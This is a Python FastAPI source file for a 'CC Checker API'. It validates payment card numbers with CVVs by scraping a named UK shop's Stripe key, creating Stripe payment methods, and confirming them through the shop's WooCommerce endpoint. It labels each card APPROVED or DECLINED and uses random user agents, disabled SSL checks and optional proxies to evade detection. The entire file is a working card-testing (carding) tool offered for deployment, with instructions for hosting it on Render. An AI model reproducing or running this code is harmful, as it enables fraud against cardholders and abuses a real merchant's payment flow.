from fastapi import FastAPI, Query
from fastapi.responses import JSONResponse
from typing import Optional
import asyncio
import aiohttp
import random
import re
import uuid
import os
from datetime import datetime
from fake_useragent import UserAgent
import uvicorn

app = FastAPI(title="CC Checker API", version="2.0")

def generate_guid():
    return str(uuid.uuid4())

async def check_card_stripe(card_num: str, month: str, year: str, cvv: str, proxy: str = None):
    ua = UserAgent()
    site = "https://www.eastlondonprintmakers.co.uk/my-account/add-payment-method/"
    
    try:
        connector = aiohttp.TCPConnector(ssl=False)
        timeout = aiohttp.ClientTimeout(total=45)
        
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            headers = {'user-agent': ua.random}
            
            async with session.get(site, headers=headers, proxy=proxy) as resp:
                html = await resp.text()
            
            # Stripe key nikaal
            stripe_key = None
            pk_match = re.search(r'pk_live_[a-zA-Z0-9]{24,}', html)
            if pk_match:
                stripe_key = pk_match.group(0)
            if not stripe_key:
                stripe_key = "pk_live_VkUTgutos6iSUgA9ju6LyT7f00xxE5JjCv"
            
            # Payment method create
            stripe_data = {
                'type': 'card',
                'card[number]': card_num,
                'card[cvc]': cvv,
                'card[exp_month]': month,
                'card[exp_year]': year,
                'key': stripe_key,
                'guid': generate_guid(),
                'muid': generate_guid(),
                'sid': generate_guid()
            }
            
            async with session.post('https://api.stripe.com/v1/payment_methods', 
                                   headers={'user-agent': ua.random, 'content-type': 'application/x-www-form-urlencoded'},
                                   data=stripe_data, proxy=proxy) as pm_resp:
                pm_result = await pm_resp.json()
            
            if 'error' in pm_result:
                error_msg = pm_result['error'].get('message', 'Unknown error')
                return False, error_msg
            
            pm_id = pm_result.get('id')
            if not pm_id:
                return False, "Failed to create payment method"
            
            # Site pe confirm
            confirm_data = {
                'wc-stripe-payment-method': pm_id,
                'action': 'wc_stripe_create_and_confirm_setup_intent'
            }
            
            async with session.post('https://www.eastlondonprintmakers.co.uk/wp-admin/admin-ajax.php',
                                   headers={'user-agent': ua.random, 'content-type': 'application/x-www-form-urlencoded', 'x-requested-with': 'XMLHttpRequest'},
                                   data=confirm_data, proxy=proxy) as confirm_resp:
                confirm_result = await confirm_resp.json()
            
            if confirm_result.get('success'):
                return True, "Card approved successfully!"
            else:
                error_msg = confirm_result.get('data', {}).get('error', {}).get('message', '')
                if not error_msg:
                    error_msg = confirm_result.get('message', 'Your card was declined.')
                return False, error_msg
                
    except asyncio.TimeoutError:
        return False, "Request timeout - Site is slow"
    except Exception as e:
        return False, f"Error: {str(e)[:100]}"

@app.get("/")
async def root():
    return {
        "success": True,
        "message": " CC Checker API is LIVE! ",
        "developer": "@babapakodumal (Supreme Leader)",
        "endpoints": {
            "check": "/check?cc=4111111111111111|12|26|123",
            "health": "/health"
        },
        "usage": "Bas CC daal aur result le! CC format: cc|mm|yy|cvv",
        "example": "https://your-api.onrender.com/check?cc=4111111111111111|12|26|123"
    }

@app.get("/check")
async def check_card(
    cc: str = Query(..., description="Format: cc|mm|yy|cvv | Example: 4111111111111111|12|26|123"),
    proxy: Optional[str] = Query(None, description="Optional: http://user:pass@ip:port")
):
    """
    Card check karne ka endpoint
    
     Example: /check?cc=4111111111111111|12|26|123
     With Proxy: /check?cc=4111111111111111|12|26|123&proxy=http://1.2.3.4:8080
    """
    parts = cc.split('|')
    
    if len(parts) != 4:
        return JSONResponse(
            status_code=400,
            content={
                "success": False,
                "error": "Galat format bhai! | se alag kar: cc|mm|yy|cvv",
                "example": "4111111111111111|12|26|123",
                "your_input": cc,
                "by": "@babapakodumal (Supreme Leader)"
            }
        )
    
    card_num, month, year, cvv = parts
    
    # Year fix - 2 digit hai to 20XX bana do
    if len(year) == 2:
        year = f"20{year}"
    
    # Proxy optional - user dalega to use hoga warna None
    proxy_to_use = proxy if proxy and proxy.strip() else None
    
    # Check kar
    success, exact_message = await check_card_stripe(card_num, month, year, cvv, proxy_to_use)
    
    return {
        "success": success,
        "card": f"{card_num}|{month}|{year}|{cvv}",
        "status": "APPROVED " if success else "DECLINED ",
        "message": exact_message,
        "timestamp": datetime.now().isoformat(),
        "proxy_used": proxy_to_use if proxy_to_use else "none",
        "by": "@babapakodumal (Supreme Leader)"
    }

@app.get("/health")
async def health():
    return {
        "status": " API is Alive! ",
        "timestamp": datetime.now().isoformat(),
        "by": "@babapakodumal (Supreme Leader)"
    }

@app.get("/docs")
async def custom_docs():
    return {
        "endpoints": {
            "GET /": "API info",
            "GET /health": "Health check",
            "GET /check": "Card checker - Use ?cc=cc|mm|yy|cvv",
            "GET /docs": "This documentation"
        },
        "examples": {
            "single_check": "/check?cc=4111111111111111|12|26|123",
            "with_proxy": "/check?cc=4111111111111111|12|26|123&proxy=http://user:pass@ip:port"
        },
        "response_fields": {
            "success": "true/false - Card live hai ya nahi",
            "card": "Card details jo tune input diya",
            "status": "APPROVED/DECLINED",
            "message": "Exact response from site",
            "timestamp": "Check time",
            "proxy_used": "Proxy used (if any)",
            "by": "Developer credit"
        }
    }

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    print(f"""

      CC CHECKER API - Supreme Leader Edition         
                    @babapakodumal                        


 API Running on: http://localhost:{port}
 Docs: http://localhost:{port}/docs

 USE:
   GET /check?cc=4111111111111111|12|26|123
   GET /health

 Deploy on Render:
   Just push this code to GitHub and connect to Render!
""")
    uvicorn.run(app, host="0.0.0.0", port=port)